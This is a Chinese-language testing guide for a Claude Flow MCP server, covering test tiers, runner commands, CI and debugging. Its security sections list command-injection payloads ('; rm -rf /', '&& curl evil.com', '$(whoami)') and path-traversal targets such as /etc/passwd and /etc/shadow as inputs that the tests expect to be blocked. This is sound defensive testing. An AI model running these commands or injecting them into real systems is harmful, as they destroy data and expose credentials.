# Claude Flow MCP 测试指南

本文档提供了Claude Flow MCP服务器全面测试的详细指导。

## 🏗️ 测试架构概览

### 测试层次结构

```
测试金字塔
    /\
   /E2E\     P2: 端到端测试 - 完整用户场景
  /____\
 /Integration\  P2: 集成测试 - 方法间协作
/__________\
/Unit Tests \  P1: 单元测试 - 核心方法
/____________\
/Security   \  P0: 安全测试 - 关键防护
```

### 测试优先级

- **P0 (关键)**: 安全测试 - 命令注入、资源限制等安全防护
- **P1 (高)**: 单元测试 - 所有9个核心方法的基本功能
- **P2 (中)**: 集成/E2E测试 - 方法协作和完整工作流
- **P3 (低)**: 性能/回归测试 - 性能基准和已修复问题验证

## 🚀 快速开始

### 环境准备

1. **安装依赖**
   ```bash
   pip install -r requirements-test.txt
   ```

2. **检查环境**
   ```bash
   python run_tests.py --report-only
   ```

### 快速测试

```bash
# Windows
test.bat quick

# Unix/Linux/macOS  
./test.sh quick
```

这将运行P0安全测试和P1单元测试，通常在5分钟内完成。

## 📋 详细测试说明

### P0 安全测试 (test_mcp_security.py)

**目的**: 验证关键安全修复和防护措施

**测试内容**:
- 命令注入防护 (shell特殊字符过滤)
- 资源限制 (文件大小、目录深度、文件数量)
- 输入验证 (路径遍历、特殊字符、编码攻击)
- 配置安全 (调试信息泄漏、并发请求处理)

**运行方式**:
```bash
# 单独运行安全测试
./test.sh security

# 或使用pytest
pytest tests/test_mcp_security.py -v -m security
```

**预期结果**: 所有安全防护应该正常工作，攻击应该被阻止。

### P1 单元测试 (test_mcp_unit.py)

**目的**: 测试所有9个核心方法的基本功能

**测试的方法**:
1. `init_mcp` - 初始化和使用指南
2. `list_scenarios` - 场景列表
3. `get_scenario_info` - 场景详情
4. `analyze_structure` - 代码结构分析  
5. `pack_files` - 文件打包
6. `pack_claude_md` - Claude.md文件收集
7. `run_scenario` - 场景执行 (在集成测试中)
8. `run_workflow` - 工作流执行 (在集成测试中)
9. `run_custom` - 自定义步骤 (在集成测试中)

**运行方式**:
```bash
./test.sh unit
```

**预期结果**: 基本功能正常，错误处理适当，输出格式一致。

### P2 集成测试 (test_mcp_integration.py)

**目的**: 测试方法间的协作和复杂工作流

**测试场景**:
- 场景执行 (带变量、dry_run、错误处理)
- 工作流执行 (条件分支、并行步骤)
- 自定义步骤链 (多步骤变量传递)
- 方法间一致性验证

**运行方式**:
```bash  
./test.sh integration
```

### P2 端到端测试 (test_mcp_e2e.py)

**目的**: 测试完整用户场景和真实工作流

**测试场景**:
- 新用户入门流程
- 完整代码审查工作流
- 安全审计工作流
- 自定义工作流创建和执行
- 多语言项目分析

**运行方式**:
```bash
./test.sh e2e
```

### P3 性能测试 (test_mcp_performance.py)

**目的**: 验证性能基准和负载处理能力

**测试类型**:
- 响应时间测试 (< 1秒 for simple operations)
- 吞吐量测试 (并发请求处理)
- 内存使用测试 (内存泄漏检测)
- 可扩展性测试 (大文件、深目录、高负载)

**运行方式**:
```bash
./test.sh performance
```

**注意**: 性能测试可能需要较长时间 (10-30分钟)。

### P3 回归测试 (test_mcp_regression.py)

**目的**: 验证已修复的问题和向后兼容性

**测试内容**:
- 已修复的安全问题不再出现
- v1.0场景格式兼容性
- 已知bug修复验证
- 配置文件处理兼容性

**运行方式**:
```bash
./test.sh regression
```

## 🛠️ 测试工具使用

### run_tests.py - 主测试运行器

功能全面的Python测试运行器，支持多种测试模式。

```bash
# 基本用法
python run_tests.py --test [TEST_TYPE]

# 可用的测试类型
--test security      # P0安全测试
--test unit          # P1单元测试  
--test integration   # P2集成测试
--test e2e           # P2端到端测试
--test performance   # P3性能测试
--test regression    # P3回归测试
--test quality       # 代码质量检查
--test all           # 所有单独测试文件
--quick              # 快速测试 (P0+P1)
--ci                 # CI模式 (完整测试)
```

### 便捷脚本

**Windows:**
```batch
test.bat [TEST_TYPE]
```

**Unix/Linux/macOS:**
```bash
./test.sh [TEST_TYPE]
```

### generate_test_report.py - 报告生成器

生成详细的HTML测试报告。

```bash
python generate_test_report.py
```

生成的报告包括:
- 测试摘要统计
- 各测试套件详情
- 代码覆盖率信息
- 安全扫描结果
- 可视化图表

## 📊 CI/CD 集成

### GitHub Actions

项目包含完整的GitHub Actions工作流 (`.github/workflows/test.yml`)：

- **自动触发**: 推送到main/develop分支，PR创建
- **并行执行**: 不同测试套件并行运行
- **多Python版本**: 测试Python 3.8-3.11
- **自动报告**: 生成测试报告和覆盖率报告
- **部署门控**: 所有测试通过后才允许部署

### 本地CI模式

模拟CI环境运行完整测试套件：

```bash
python run_tests.py --ci
```

## 🎯 测试最佳实践

### 编写测试用例

1. **遵循AAA模式**: Arrange, Act, Assert
2. **使用描述性名称**: `test_analyze_structure_with_valid_path`
3. **测试边界条件**: 空输入、超大输入、无效输入
4. **使用fixtures**: 共享测试数据和设置
5. **保持独立性**: 每个测试都应该能独立运行

### 使用测试fixture

```python
@pytest.fixture
def sample_project(temp_dir):
    """创建示例项目结构"""
    # 创建测试文件...
    return temp_dir

async def test_analyze_with_sample(mcp_client, sample_project):
    result = await mcp_client.call_tool("analyze_structure", {
        "path": str(sample_project)
    })
    assert result.data.get("success") is True
```

### 参数化测试

```python
@pytest.mark.parametrize("malicious_input", [
    "; rm -rf /",
    "&& curl evil.com", 
    "$(whoami)"
])
async def test_command_injection_blocked(mcp_client, malicious_input):
    result = await mcp_client.call_tool("analyze_structure", {
        "path": malicious_input
    })
    assert result.data.get("success") is False
```

## 🔍 调试测试失败

### 查看详细输出

```bash
# 显示详细错误信息
pytest tests/test_mcp_unit.py -v --tb=long

# 显示print输出
pytest tests/test_mcp_unit.py -s

# 在第一个失败处停止
pytest tests/test_mcp_unit.py -x
```

### 运行特定测试

```bash
# 运行特定测试类
pytest tests/test_mcp_unit.py::TestAnalyzeStructure

# 运行特定测试方法
pytest tests/test_mcp_unit.py::TestAnalyzeStructure::test_analyze_current_directory

# 使用关键字过滤
pytest tests/test_mcp_unit.py -k "analyze"
```

### 调试异步测试

```python
import asyncio
import pytest

@pytest.mark.asyncio
async def test_with_debug():
    # 添加断点
    import pdb; pdb.set_trace()
    
    # 或使用logging
    import logging
    logging.basicConfig(level=logging.DEBUG)
    logger = logging.getLogger(__name__)
    logger.debug("Debug message")
```

## 📈 性能基准

### 建立基准线

首次运行性能测试会建立基准线：

```bash
pytest tests/test_mcp_performance.py::TestPerformanceBenchmarks::test_establish_performance_baselines
```

基准数据保存在 `tests/performance_baselines.json`。

### 性能回归检测

后续运行会与基准线对比：

```bash
pytest tests/test_mcp_performance.py::TestPerformanceBenchmarks::test_compare_with_baselines
```

如果性能退化超过50%，测试会失败。

### 更新基准线

当做了性能优化后，可以更新基准线：

```bash
# 删除旧基准线
rm tests/performance_baselines.json

# 重新建立基准线
pytest tests/test_mcp_performance.py::TestPerformanceBenchmarks::test_establish_performance_baselines
```

## 🛡️ 安全测试重点

### 验证的攻击向量

1. **命令注入**
   - Shell特殊字符 (`;`, `|`, `&`, `$`, `` ` ``)
   - 命令链接 (`&&`, `||`, `;;`)
   - 子命令执行 (`$(cmd)`, `` `cmd` ``)

2. **路径遍历**
   - 相对路径 (`../../../etc/passwd`)
   - 绝对路径 (`/etc/shadow`)
   - URL编码 (`%2e%2e%2f`)

3. **资源耗尽**
   - 大文件 (>10MB)
   - 深目录 (>20层)
   - 大量文件 (>10000个)

4. **输入验证**
   - NULL字节注入
   - Unicode控制字符
   - Windows保留名 (CON, PRN, AUX)

### 安全测试通过标准

- 所有恶意输入都被安全阻止
- 错误消息不泄漏敏感信息
- 资源使用受到合理限制
- 并发请求处理安全

## 📋 测试清单

在发布前，请确认以下测试都通过：

### P0 关键测试 ✅
- [ ] 命令注入防护测试
- [ ] 路径遍历防护测试
- [ ] 资源限制测试
- [ ] 输入验证测试

### P1 核心功能测试 ✅  
- [ ] 所有9个核心方法单元测试
- [ ] 参数验证测试
- [ ] 错误处理测试
- [ ] 输出格式一致性测试

### P2 集成测试 ✅
- [ ] 场景执行测试
- [ ] 工作流执行测试
- [ ] 方法间协作测试
- [ ] 端到端用户场景测试

### P3 质量保证测试 ✅
- [ ] 性能基准测试
- [ ] 内存泄漏测试
- [ ] 回归测试
- [ ] 代码质量检查

### 代码覆盖率 📊
- [ ] 单元测试覆盖率 ≥ 90%
- [ ] 集成测试覆盖主要路径
- [ ] 关键安全代码100%覆盖

## 🔧 自定义测试

### 添加新测试用例

1. **选择适当的测试文件**:
   - 安全相关 → `test_mcp_security.py`
   - 单个方法功能 → `test_mcp_unit.py`
   - 方法协作 → `test_mcp_integration.py`
   - 完整场景 → `test_mcp_e2e.py`

2. **使用适当的标记**:
   ```python
   @pytest.mark.security  # 安全测试
   @pytest.mark.unit      # 单元测试
   @pytest.mark.integration # 集成测试
   @pytest.mark.e2e       # 端到端测试
   @pytest.mark.performance # 性能测试
   @pytest.mark.slow      # 慢速测试
   ```

3. **遵循命名约定**:
   ```python
   async def test_[method_name]_[scenario]_[expected_outcome](self, mcp_client):
       """测试[方法名]在[场景]下的[预期结果]"""
   ```

### 扩展测试fixture

在 `conftest.py` 中添加新的fixture：

```python
@pytest.fixture
def complex_project_structure(temp_dir):
    """创建复杂项目结构用于特殊测试"""
    # 创建特殊的测试数据...
    return temp_dir
```

## ❓ 常见问题

### Q: 测试运行很慢，如何提速？
A: 使用 `--quick` 模式只运行关键测试，或使用 `-x` 在第一个失败时停止。

### Q: 如何跳过某些测试？
A: 使用pytest标记：`pytest -m "not slow"` 跳过慢速测试。

### Q: 测试在CI中通过但本地失败？
A: 检查Python版本、依赖版本，使用 `--ci` 模式模拟CI环境。

### Q: 如何测试特定的安全场景？
A: 扩展 `malicious_inputs` fixture或直接在测试中添加新的攻击向量。

### Q: 性能测试不稳定怎么办？
A: 性能测试容易受环境影响，可以调整阈值或在专用测试环境运行。

## 📚 相关文档

- [pytest文档](https://docs.pytest.org/)
- [pytest-asyncio文档](https://pytest-asyncio.readthedocs.io/)
- [Coverage.py文档](https://coverage.readthedocs.io/)
- [MCP协议规范](https://modelcontextprotocol.io/)

---

**🎯 目标**: 确保Claude Flow MCP服务器的稳定性、安全性和可靠性！